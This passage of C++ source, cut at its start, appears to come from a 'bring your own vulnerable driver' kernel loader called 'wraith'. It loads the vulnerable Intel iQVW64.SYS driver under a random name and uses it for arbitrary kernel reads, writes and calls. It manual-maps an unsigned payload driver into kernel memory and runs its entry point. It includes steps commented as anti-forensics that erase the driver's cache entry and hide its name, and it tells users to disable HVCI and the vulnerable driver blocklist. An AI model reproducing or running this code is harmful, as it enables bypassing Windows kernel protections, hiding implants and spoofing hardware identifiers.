    uint64_t lockAddr = 0, tableAddr = 0, m = 0;
    if (k.findPatternInSection(k.ntoskrnl, "PAGE", kPat1, kMask1, &m)) {
        lockAddr = followRip(m + 0x1c);
    } else if (k.findPatternInSection(k.ntoskrnl, "PAGE", kPat3, kMask3, &m)) {
        lockAddr = followRip(m + 0x10);
    } else if (k.findPatternInSection(k.ntoskrnl, "PAGE", kPat4, kMask4, &m)) {
        lockAddr = followRip(m + 0x13);
    }
    if (k.findPatternInSection(k.ntoskrnl, "PAGE", kPat2, kMask2, &m)) {
        uint32_t disp = 0;
        if (readDword(m + 6, disp)) tableAddr = m + 0x0a + (int64_t)(int32_t)disp;
    } else if (k.findPatternInSection(k.ntoskrnl, "PAGE", kPat5, kMask5, &m)) {
        uint32_t disp = 0;
        if (readDword(m + 2 + 6, disp)) tableAddr = m + 2 + 0x0a + (int64_t)(int32_t)disp;
    }
    if (!lockAddr || !tableAddr) return;

    /* Only touch the cache table when both pattern-derived addresses land
       inside ntoskrnl. */
    uint64_t ntEnd = 0;
    if (!k.moduleBounds(k.ntoskrnl, &ntEnd)) return;
    if (lockAddr < k.ntoskrnl || lockAddr >= ntEnd || tableAddr < k.ntoskrnl || tableAddr >= ntEnd) return;

    uint64_t pAcquire = k.resolveExport(k.ntoskrnl, "ExAcquireResourceExclusiveLite");
    uint64_t pRelease = k.resolveExport(k.ntoskrnl, "ExReleaseResourceLite");
    uint64_t pLookup = k.resolveExport(k.ntoskrnl, "RtlLookupElementGenericTableAvl");
    uint64_t pDelete = k.resolveExport(k.ntoskrnl, "RtlDeleteElementGenericTableAvl");
    if (!pAcquire || !pRelease || !pLookup || !pDelete) return;

    uint64_t acquired = 0;
    if (!k.callKernel(pAcquire, lockAddr, 0, 0, &acquired) || !(acquired & 0xFF)) return;

    uint32_t peOff = rd32(iqvw64.data() + 0x3C);
    uint32_t timestamp = 0;
    if ((size_t)peOff + 12 <= iqvw64.size()) timestamp = rd32(iqvw64.data() + peOff + 8);

    std::wstring base = tempPath;
    size_t slash = base.find_last_of(L"\\/");
    if (slash != std::wstring::npos) base = base.substr(slash + 1);
    std::wstring candidates[2] = {base, base.substr(0, base.find_last_of(L'.'))};

    struct CacheKey {
        uint64_t zero0, zero8;
        UNICODE_STRING name;
        uint32_t timeDateStamp;
        uint32_t pad;
        uint64_t zero28, zero30;
    };
    for (const std::wstring &candidate : candidates) {
        if (candidate.empty()) continue;
        std::vector<wchar_t> nameBuf(candidate.begin(), candidate.end());
        nameBuf.push_back(0);
        CacheKey key{};
        key.name.Buffer = nameBuf.data();
        key.name.Length = (USHORT)((nameBuf.size() - 1) * sizeof(wchar_t));
        key.name.MaximumLength = (USHORT)(nameBuf.size() * sizeof(wchar_t));
        key.timeDateStamp = timestamp;
        uint64_t element = 0;
        if (!k.callKernel(pLookup, tableAddr, (uint64_t)(uintptr_t)&key, 0, &element)) continue;
        if (!element) continue;
        uint64_t ignored = 0;
        k.callKernel(pDelete, tableAddr, element, 0, &ignored);
        uint32_t count = 0;
        if (readDword(tableAddr + 0x40, count) && count > 0) {
            --count;
            k.io.kernelWrite(tableAddr + 0x40, &count, sizeof(count));
        }
        break;
    }
    uint64_t ignored = 0;
    k.callKernel(pRelease, lockAddr, 0, 0, &ignored);
}

/* ------------------------------------------------------------------------- */
/* Manual PE64 mapping into kernel pool.                                     */
/* ------------------------------------------------------------------------- */
struct PeInfo {
    uint64_t imageBase = 0;
    uint32_t sizeOfImage = 0, sizeOfHeaders = 0, entryRva = 0, firstSectionVa = 0;
    uint32_t importRva = 0, importSize = 0, relocRva = 0, relocSize = 0, loadcfgRva = 0, loadcfgSize = 0;
    struct Section {
        uint32_t va, vsize, raw, rawSize, characteristics;
    };
    std::vector<Section> sections;

    bool parse(const std::vector<uint8_t> &image)
    {
        if (image.size() < 0x40) return false;
        if (rd16(image.data()) != 0x5A4D) return false;
        uint32_t peOff = rd32(image.data() + 0x3C);
        if ((size_t)peOff + 0x108 > image.size()) return false;
        if (rd32(image.data() + peOff) != 0x00004550) return false;
        const uint8_t *coff = image.data() + peOff + 4;
        if (rd16(coff) != 0x8664) return false;
        uint16_t numSections = rd16(coff + 2);
        uint16_t optSize = rd16(coff + 16);
        const uint8_t *opt = coff + 20;
        if ((size_t)(opt - image.data()) + 0x70 > image.size() || rd16(opt) != 0x20B) return false;
        entryRva = rd32(opt + 0x10);
        imageBase = rd64(opt + 0x18);
        sizeOfImage = rd32(opt + 0x38);
        sizeOfHeaders = rd32(opt + 0x3C);
        if (sizeOfImage < 0x1000 || sizeOfImage > 0x2000000) return false;
        uint32_t numDirs = rd32(opt + 0x6C);
        auto dir = [&](uint32_t i, uint32_t &rva, uint32_t &size) {
            if (i >= numDirs) return;
            size_t off = 0x70 + (size_t)i * 8;
            if ((size_t)(opt - image.data()) + off + 8 > image.size()) return;
            rva = rd32(opt + off);
            size = rd32(opt + off + 4);
        };
        dir(1, importRva, importSize);
        dir(5, relocRva, relocSize);
        dir(10, loadcfgRva, loadcfgSize);
        const uint8_t *sec = opt + optSize;
        for (uint16_t i = 0; i < numSections; i++) {
            if ((size_t)(sec - image.data()) + 40 > image.size()) return false;
            Section s{rd32(sec + 12), rd32(sec + 8), rd32(sec + 20), rd32(sec + 16), rd32(sec + 36)};
            if (i == 0) firstSectionVa = s.va;
            sections.push_back(s);
            sec += 40;
        }
        return !sections.empty() && firstSectionVa != 0 && firstSectionVa < sizeOfImage;
    }
};

bool applyRelocations(const PeInfo &pe, std::vector<uint8_t> &local, int64_t delta)
{
    if (delta == 0 || pe.relocRva == 0 || pe.relocSize == 0) return true;
    uint32_t offset = 0;
    while (offset + 8 <= pe.relocSize) {
        uint64_t hdrOff = (uint64_t)pe.relocRva + offset;
        if (hdrOff + 8 > local.size()) return false;
        uint32_t pageRva = rd32(local.data() + hdrOff);
        uint32_t blockSize = rd32(local.data() + hdrOff + 4);
        if (blockSize < 8 || offset + blockSize > pe.relocSize) break;
        uint32_t count = (blockSize - 8) / 2;
        for (uint32_t i = 0; i < count; i++) {
            uint64_t entOff = hdrOff + 8 + (uint64_t)i * 2;
            if (entOff + 2 > local.size()) return false;
            uint16_t entry = rd16(local.data() + entOff);
            uint32_t type = entry >> 12;
            uint32_t rva = pageRva + (entry & 0xFFF);
            if (type == 0) continue;
            if (type == 10) { /* IMAGE_REL_BASED_DIR64 */
                if ((uint64_t)rva + 8 > local.size()) return false;
                uint64_t value = rd64(local.data() + rva);
                value = (uint64_t)((int64_t)value + delta);
                std::memcpy(local.data() + rva, &value, 8);
            } else if (type == 3) { /* IMAGE_REL_BASED_HIGHLOW */
                if ((uint64_t)rva + 4 > local.size()) return false;
                uint32_t value = rd32(local.data() + rva);
                value = (uint32_t)((int64_t)value + (int32_t)delta);
                std::memcpy(local.data() + rva, &value, 4);
            }
        }
        offset += blockSize;
    }
    return true;
}

constexpr uint64_t kDefaultSecurityCookie = 0x00000002B992DDFA232ULL;

/* MSVC's x64 __security_check_cookie rotates the cookie left by 16 and
   fast-fails unless the top 16 bits are zero (the cookie is a 48-bit value),
   and it rejects the linker default. */
uint64_t freshSecurityCookie()
{
    uint8_t bytes[8];
    wraith_random_bytes(bytes, sizeof(bytes));
    uint64_t value = 0;
    std::memcpy(&value, bytes, sizeof(value));
    value ^= ((uint64_t)GetCurrentProcessId() << 32) ^ (uint64_t)GetCurrentThreadId() ^ GetTickCount64();
    value &= 0x0000FFFFFFFFFFFFULL;
    if (value == 0 || value == kDefaultSecurityCookie) {
        value = (value ^ 0x00002B99A5C3D1E7ULL) & 0x0000FFFFFFFFFFFFULL;
        if (value == 0 || value == kDefaultSecurityCookie) value ^= 0xA5ULL;
    }
    return value;
}

/* A manual-mapped image needs its __security_cookie initialized: MSVC driver
   startup fast-fails (int 0x29, FAST_FAIL_GS_COOKIE_INIT) when the cookie still
   holds the linker default. The load config directory stores the cookie's
   address, not its value. */
void initializeSecurityCookie(const PeInfo &pe, std::vector<uint8_t> &local, uint64_t kernelBase)
{
    if (!pe.loadcfgRva || (uint64_t)pe.loadcfgRva + 0x60 > local.size()) return;
    uint64_t fieldRva = (uint64_t)pe.loadcfgRva + 0x58;
    uint64_t field = rd64(local.data() + fieldRva);
    if (field == kDefaultSecurityCookie) {
        uint64_t value = freshSecurityCookie();
        std::memcpy(local.data() + fieldRva, &value, 8);
        return;
    }
    uint64_t cookieOff = 0;
    if (field >= kernelBase && field - kernelBase < local.size()) {
        cookieOff = field - kernelBase;
    } else if (field >= pe.imageBase && field - pe.imageBase < local.size()) {
        cookieOff = field - pe.imageBase;
    } else if (field != 0 && field < local.size()) {
        cookieOff = field;
    }
    if (cookieOff == 0 || cookieOff + 8 > local.size()) return;
    uint64_t current = rd64(local.data() + cookieOff);
    if (current != kDefaultSecurityCookie && current != 0) return;
    uint64_t value = freshSecurityCookie();
    std::memcpy(local.data() + cookieOff, &value, 8);
    if (cookieOff + 16 <= local.size() && rd64(local.data() + cookieOff + 8) == ~kDefaultSecurityCookie) {
        uint64_t complement = ~value;
        std::memcpy(local.data() + cookieOff + 8, &complement, 8);
    }
}

bool resolveImports(const KernelApi &k, const PeInfo &pe, std::vector<uint8_t> &local, std::string *missing)
{
    if (pe.importRva == 0 || pe.importSize == 0) return true;
    for (uint32_t i = 0;; i++) {
        uint64_t descOff = (uint64_t)pe.importRva + (uint64_t)i * 20;
        if (descOff + 20 > local.size()) return false;
        const uint8_t *desc = local.data() + descOff;
        uint32_t originalFirstThunk = rd32(desc);
        uint32_t nameRva = rd32(desc + 12);
        uint32_t firstThunk = rd32(desc + 16);
        if (!originalFirstThunk && !nameRva && !firstThunk) break;
        if ((uint64_t)nameRva >= local.size()) return false;
        std::string dllName(reinterpret_cast<const char *>(local.data() + nameRva));
        size_t slash = dllName.find_last_of("\\/");
        std::string moduleName = slash == std::string::npos ? dllName : dllName.substr(slash + 1);
        uint64_t moduleBase = k.findModule(moduleName);
        if (!moduleBase) moduleBase = k.ntoskrnl;
        uint32_t thunkRva = originalFirstThunk ? originalFirstThunk : firstThunk;
        for (uint32_t j = 0;; j++) {
            uint64_t thunkOff = (uint64_t)thunkRva + (uint64_t)j * 8;
            if (thunkOff + 8 > local.size()) return false;
            uint64_t thunk = rd64(local.data() + thunkOff);
            if (!thunk) break;
            if (thunk & 0x8000000000000000ULL) {
                if (missing) *missing = moduleName + " ordinal import";
                return false;
            }
            uint64_t nameOff = (uint64_t)(thunk & 0x7FFFFFFF) + 2;
            if (nameOff >= local.size()) return false;
            const char *func = reinterpret_cast<const char *>(local.data() + nameOff);
            uint64_t resolved = k.resolveExport(moduleBase, func);
            if (!resolved) {
                if (missing) *missing = moduleName + "!" + func;
                return false;
            }
            uint64_t iatOff = (uint64_t)firstThunk + (uint64_t)j * 8;
            if (iatOff + 8 > local.size()) return false;
            std::memcpy(local.data() + iatOff, &resolved, 8);
        }
    }
    return true;
}

/* Find the payload config struct: the magic in a writable section followed by
   the matching version field. */
bool findConfigInImage(const PeInfo &pe, const std::vector<uint8_t> &local, uint64_t *rvaOut,
                       uint32_t *sizeOut)
{
    static const char kMagic[8] = {'W', 'R', 'T', 'H', 'C', 'F', 'G', '1'};
    for (const auto &s : pe.sections) {
        if ((s.characteristics & 0x80000000 /* IMAGE_SCN_MEM_WRITE */) == 0) continue;
        uint32_t span = std::max(s.vsize, s.rawSize);
        if ((uint64_t)s.va + span > local.size()) span = (uint32_t)(local.size() - s.va);
        if (span < sizeof(wraith_payload_config)) continue;
        for (uint32_t off = 0; off + sizeof(wraith_payload_config) <= span; off++) {
            const uint8_t *p = local.data() + s.va + off;
            if (std::memcmp(p, kMagic, 8) != 0) continue;
            if (rd32(p + 8) != WRAITH_PAYLOAD_VERSION) continue;
            *rvaOut = (uint64_t)s.va + off;
            *sizeOut = (uint32_t)sizeof(wraith_payload_config);
            return true;
        }
    }
    return false;
}

}  // namespace

/* ------------------------------------------------------------------------- */
/* VulnerableLoader                                                          */
/* ------------------------------------------------------------------------- */
struct VulnerableLoader::Impl {
    Ntdll nt;
    std::wstring serviceName;
    std::wstring tempPath;
    HANDLE device = INVALID_HANDLE_VALUE;
    uint64_t iqvw64Size = 0;
    uint64_t ntoskrnl = 0;
    bool debugPrivilege = false;
    bool open = false;
};

VulnerableLoader::VulnerableLoader() : impl_(new Impl()) {}
VulnerableLoader::~VulnerableLoader()
{
    close();
    delete impl_;
}

bool VulnerableLoader::isOpen() const { return impl_ && impl_->open; }

bool VulnerableLoader::open(const std::string &driverPath, std::string *error)
{
    if (error) error->clear();
    if (isOpen()) return true;
    Impl &s = *impl_;
    s.debugPrivilege = enableDebugPrivilege(s.nt);

    std::vector<uint8_t> iqvw64;
    if (!readWholeFile(driverPath, &iqvw64) || iqvw64.size() < 0x200) {
        if (error) *error = "iQVW64.SYS was not found at " + driverPath;
        return false;
    }
    s.iqvw64Size = iqvw64.size();

    s.serviceName = randomDriverName();
    s.tempPath = tempDirectory() + s.serviceName + L".sys";
    if (!writeAll(s.tempPath, iqvw64)) {
        if (error) *error = "could not write the vulnerable driver to %TEMP%";
        return false;
    }
    if (!loadKernelService(s.nt, s.serviceName, s.tempPath)) {
        DWORD err = GetLastError();
        unloadKernelService(s.nt, s.serviceName, s.tempPath);
        if (error) {
            *error = "vulnerable driver load failed";
            if (err == 577 || err == 1275 || err == 5) {
                *error += " (iQVW64.SYS was refused: check that Memory Integrity (HVCI) and the vulnerable driver blocklist are off)";
            }
        }
        return false;
    }

    s.device = CreateFileW(kDevicePath, GENERIC_READ | GENERIC_WRITE, 0, nullptr, OPEN_EXISTING, 0, nullptr);
    if (s.device == INVALID_HANDLE_VALUE) {
        unloadKernelService(s.nt, s.serviceName, s.tempPath);
        if (error) *error = "vulnerable driver load failed (\\\\.\\Nal did not open)";
        return false;
    }

    Iqvw64 io(s.device);
    KernelApi k(io);
    s.ntoskrnl = k.findModule("ntoskrnl.exe");
    if (!s.ntoskrnl) {
        CloseHandle(s.device);
        s.device = INVALID_HANDLE_VALUE;
        unloadKernelService(s.nt, s.serviceName, s.tempPath);
        if (error) {
            *error = "vulnerable driver load failed (ntoskrnl not found";
            if (!k.lookupNote.empty()) *error += ": " + k.lookupNote;
            if (!s.debugPrivilege) *error += "; SeDebugPrivilege could not be enabled";
            *error += ")";
        }
        return false;
    }
    uint8_t header[0x40] = {};
    if (!io.kernelRead(s.ntoskrnl, header, sizeof(header)) || rd16(header) != 0x5A4D) {
        CloseHandle(s.device);
        s.device = INVALID_HANDLE_VALUE;
        unloadKernelService(s.nt, s.serviceName, s.tempPath);
        if (error) *error = "vulnerable driver load failed (kernel read failed)";
        return false;
    }

    /* Anti-forensics, both best-effort like the original. */
    k.ntoskrnl = s.ntoskrnl;
    cleanupDriverCacheEntry(k, iqvw64, s.tempPath);
    hideDriverName(k, s.device);

    s.open = true;
    return true;
}

void VulnerableLoader::close()
{
    if (!impl_) return;
    Impl &s = *impl_;
    if (s.device != INVALID_HANDLE_VALUE) {
        CloseHandle(s.device);
        s.device = INVALID_HANDLE_VALUE;
    }
    if (!s.serviceName.empty()) {
        unloadKernelService(s.nt, s.serviceName, s.tempPath);
        s.serviceName.clear();
        s.tempPath.clear();
    }
    s.open = false;
    s.ntoskrnl = 0;
}

bool VulnerableLoader::mapPayload(const std::vector<uint8_t> &image, const std::vector<uint8_t> &config,
                                  bool keepResident, MapResult *out, std::string *error)
{
    if (error) error->clear();
    if (out) *out = MapResult();
    if (!isOpen()) {
        if (error) *error = "vulnerable driver is not loaded";
        return false;
    }
    Impl &s = *impl_;
    Iqvw64 io(s.device);
    KernelApi k(io);
    k.ntoskrnl = s.ntoskrnl;

    PeInfo pe;
    if (!pe.parse(image)) {
        if (error) *error = "map driver failed (not a valid x64 PE)";
        return false;
    }
    uint32_t firstVa = pe.firstSectionVa;
    size_t tailSize = (size_t)pe.sizeOfImage - firstVa;

    uint64_t pool = k.allocPool(tailSize, kTagEtwB);
    if (!pool) {
        if (error) *error = "map driver failed (no kernel pool for the payload)";
        return false;
    }
    uint64_t kernelBase = pool - firstVa;
    auto failWith = [&](const std::string &why) {
        k.freePool(pool);
        if (error) *error = "map driver failed (" + why + ")";
        return false;
    };

    std::vector<uint8_t> local(pe.sizeOfImage, 0);
    size_t headers = std::min<size_t>(pe.sizeOfHeaders ? pe.sizeOfHeaders : 0x400, std::min(image.size(), local.size()));
    std::memcpy(local.data(), image.data(), headers);
    for (const auto &sec : pe.sections) {
        if (sec.rawSize == 0 || sec.raw == 0) continue;
        if ((uint64_t)sec.raw + sec.rawSize > image.size()) return failWith("section outside the image");
        if ((uint64_t)sec.va + sec.rawSize > local.size()) return failWith("section outside SizeOfImage");
        std::memcpy(local.data() + sec.va, image.data() + sec.raw, sec.rawSize);
    }

    int64_t delta = (int64_t)(kernelBase - pe.imageBase);
    if (!applyRelocations(pe, local, delta)) return failWith("relocation failed");
    initializeSecurityCookie(pe, local, kernelBase);

    std::string missing;
    if (!resolveImports(k, pe, local, &missing)) {
        return failWith("unresolved import " + (missing.empty() ? std::string("(bad import table)") : missing));
    }

    uint64_t configRva = 0;
    uint32_t configSize = 0;
    if (!config.empty()) {
        if (!findConfigInImage(pe, local, &configRva, &configSize)) {
            return failWith("payload config marker not found");
        }
        if (config.size() > configSize) {
            return failWith("payload config larger than the image struct");
        }
        std::memcpy(local.data() + configRva, config.data(), config.size());
    }

    if (!io.kernelWrite(pool, local.data() + firstVa, tailSize)) return failWith("kernel write failed");

    uint64_t entry = kernelBase + pe.entryRva;
    uint64_t status = 0;
    if (!k.callKernel(entry, 0, 0, 0, &status)) return failWith("DriverEntry call failed");

    std::vector<uint8_t> configOut;
    if (configSize != 0) {
        configOut.assign(configSize, 0);
        if (!io.kernelRead(kernelBase + configRva, configOut.data(), configOut.size())) {
            configOut.clear();
        }
    }

    if (out) {
        out->ok = true;
        out->payloadBase = kernelBase;
        out->entry = entry;
        out->pool = pool;
        out->configAddr = configSize ? kernelBase + configRva : 0;
        out->configSize = configSize;
        out->firstSectionVa = firstVa;
        out->tailSize = (uint32_t)tailSize;
        out->driverStatus = (int32_t)status;
        out->configOut = configOut;
    }
    if (!keepResident) k.freePool(pool);
    return true;
}

bool VulnerableLoader::callEntry(const MapResult &mapped, const std::vector<uint8_t> &config,
                                 std::vector<uint8_t> *configOut, int32_t *driverStatus, std::string *error)
{
    if (error) error->clear();
    if (!isOpen() || !mapped.entry) {
        if (error) *error = "payload is not resident";
        return false;
    }
    Impl &s = *impl_;
    Iqvw64 io(s.device);
    KernelApi k(io);
    k.ntoskrnl = s.ntoskrnl;

    if (!config.empty()) {
        if (!mapped.configAddr || config.size() > mapped.configSize) {
            if (error) *error = "payload config address is invalid";
            return false;
        }
        if (!io.kernelWrite(mapped.configAddr, config.data(), config.size())) {
            if (error) *error = "could not write the payload config";
            return false;
        }
    }
    uint64_t status = 0;
    if (!k.callKernel(mapped.entry, 0, 0, 0, &status)) {
        if (error) *error = "payload entry call failed";
        return false;
    }
    if (driverStatus) *driverStatus = (int32_t)status;
    if (configOut && mapped.configAddr && mapped.configSize) {
        configOut->assign(mapped.configSize, 0);
        if (!io.kernelRead(mapped.configAddr, configOut->data(), configOut->size())) configOut->clear();
    }
    return true;
}

uint64_t VulnerableLoader::ntoskrnlBase() const { return (impl_ && impl_->open) ? impl_->ntoskrnl : 0; }

bool VulnerableLoader::freePool(uint64_t pool, std::string *error)
{
    if (error) error->clear();
    if (!isOpen()) {
        if (error) *error = "vulnerable driver is not loaded";
        return false;
    }
    Impl &s = *impl_;
    Iqvw64 io(s.device);
    KernelApi k(io);
    k.ntoskrnl = s.ntoskrnl;
    if (!k.freePool(pool)) {
        if (error) *error = "could not free the payload pool";
        return false;
    }
    return true;
}

/* ------------------------------------------------------------------------- */
/* Probe: resolve + validate the SMBIOS path through kernel reads only.      */
/* ------------------------------------------------------------------------- */
bool VulnerableLoader::probeSmbios(ProbeReport *out, std::string *error)
{
    if (error) error->clear();
    ProbeReport report;
    if (out) *out = report;
    if (!isOpen()) {
        if (error) *error = "vulnerable driver is not loaded";
        return false;
    }
    report.vulnerableDriverLoaded = true;
    Impl &s = *impl_;
    Iqvw64 io(s.device);
    KernelApi k(io);
    k.ntoskrnl = s.ntoskrnl;
    report.ntoskrnlFound = s.ntoskrnl != 0;

    static const uint8_t kPatPhys[] = {0x48, 0x8B, 0x0D, 0x00, 0x00, 0x00, 0x00, 0x48, 0x85, 0xC9, 0x74, 0x00, 0x8B, 0x15};
    static const char kMaskPhys[] = "xxx????xxxx?xx";
    static const uint8_t kPatLen[] = {0x8B, 0x1D, 0x00, 0x00, 0x00, 0x00, 0x48, 0x8B, 0xD0, 0x44, 0x8B, 0xC3, 0x48, 0x8B, 0xCD,
                                      0xE8, 0x00, 0x00, 0x00, 0x00, 0x8B, 0xD3, 0x48, 0x8B};
    static const char kMaskLen[] = "xx????xxxxxxxxxx????xxxx";

    uint64_t hit = 0;
    if (!k.findPatternExecutable(s.ntoskrnl, kPatPhys, kMaskPhys, &hit)) {
        report.notes = "WmipSMBiosTablePhysicalAddress pattern not found";
        if (out) *out = report;
        return true;
    }
    uint64_t disp = 0;
    if (!io.kernelRead(hit + 3, &disp, 4)) {
        report.notes = "pattern displacement unreadable";
        if (out) *out = report;
        return true;
    }
    uint64_t target = hit + 7 + (int64_t)(int32_t)(uint32_t)disp;
    uint64_t phys = 0;
    if (!io.kernelRead(target, &phys, 8) || phys == 0 || phys > 0xFFFFFFFFULL) {
        report.notes = "SMBIOS physical address implausible";
        if (out) *out = report;
        return true;
    }
    uint64_t lenHit = 0;
    if (!k.findPatternExecutable(s.ntoskrnl, kPatLen, kMaskLen, &lenHit)) {
        report.notes = "WmipSMBiosTableLength pattern not found";
        if (out) *out = report;
        return true;
    }
    if (!io.kernelRead(lenHit + 2, &disp, 4)) {
        report.notes = "length displacement unreadable";
        if (out) *out = report;
        return true;
    }
    target = lenHit + 6 + (int64_t)(int32_t)(uint32_t)disp;
    uint32_t length = 0;
    if (!io.kernelRead(target, &length, 4) || length < 0x30 || length > WRAITH_SMBIOS_MAX_LEN) {
        report.notes = "SMBIOS length implausible";
        if (out) *out = report;
        return true;
    }
    report.smbiosPatternFound = true;
    report.physical = phys;
    report.smbiosLength = length;

    uint32_t mapStatus = 0;
    uint64_t mapped = io.mapIoSpace(phys, length, &mapStatus);
    if (!mapped || mapStatus != 0) {
        report.notes = "could not map the SMBIOS physical table";
        if (out) *out = report;
        return true;
    }
    std::vector<uint8_t> table(length, 0);
    bool readOk = io.kernelRead(mapped, table.data(), table.size());
    io.unmapIoSpace(mapped, length);
    if (!readOk) {
        report.notes = "could not read the SMBIOS table";
        if (out) *out = report;
        return true;
    }
    char reason[64];
    if (!wraith_smbios_validate(table.data(), table.size(), reason, sizeof(reason))) {
        report.notes = std::string("table rejected: ") + reason;
        if (out) *out = report;
        return true;
    }
    uint32_t structures = 0;
    (void)wraith_smbios_count(table.data(), table.size(), &structures);
    report.tableValid = true;
    report.smbiosStructures = structures;
    report.notes = "SMBIOS table validated through the vulnerable driver";
    if (out) *out = report;
    return true;
}

bool VulnerableLoader::runProbe(const std::string &driverPath, ProbeReport *out, std::string *error)
{
    if (error) error->clear();
    if (out) *out = ProbeReport();
    VulnerableLoader loader;
    if (!loader.open(driverPath, error)) return false;
    bool ok = loader.probeSmbios(out, error);
    loader.close();
    return ok;
}

/* ------------------------------------------------------------------------- */

std::string defaultVulnerableDriverPath()
{
    return paths::join(paths::join(paths::exeDir(), "drivers"), "iQVW64.SYS");
}

std::string defaultRealDriverPath()
{
    return paths::join(paths::join(paths::exeDir(), "drivers"), "HyperionSpoofer-Driver.sys");
}

std::string defaultPayloadPath() { return paths::join(paths::exeDir(), "WraithPayload.sys"); }

bool readWholeFile(const std::string &path, std::vector<uint8_t> *out)
{
    if (!out) return false;
    out->clear();
    HANDLE h = CreateFileW(paths::widen(path).c_str(), GENERIC_READ, FILE_SHARE_READ, nullptr, OPEN_EXISTING, 0,
                           nullptr);
    if (h == INVALID_HANDLE_VALUE) return false;
    LARGE_INTEGER size{};
    if (!GetFileSizeEx(h, &size) || size.QuadPart <= 0 || size.QuadPart > 16 * 1024 * 1024) {
        CloseHandle(h);
        return false;
    }
    out->resize((size_t)size.QuadPart);
    DWORD got = 0;
    bool ok = ReadFile(h, out->data(), (DWORD)out->size(), &got, nullptr) && got == out->size();
    CloseHandle(h);
    if (!ok) out->clear();
    return ok;
}

std::string formatHex64(uint64_t value)
{
    char buf[24];
    std::snprintf(buf, sizeof(buf), "%016llx", (unsigned long long)value);
    return buf;
}

bool parseHex64(const std::string &text, uint64_t *out)
{
    if (!out || text.empty()) return false;
    char *end = nullptr;
    unsigned long long v = std::strtoull(text.c_str(), &end, 16);
    if (!end || *end != 0) return false;
    *out = (uint64_t)v;
    return true;
}

}  // namespace byovd
}  // namespace wraith
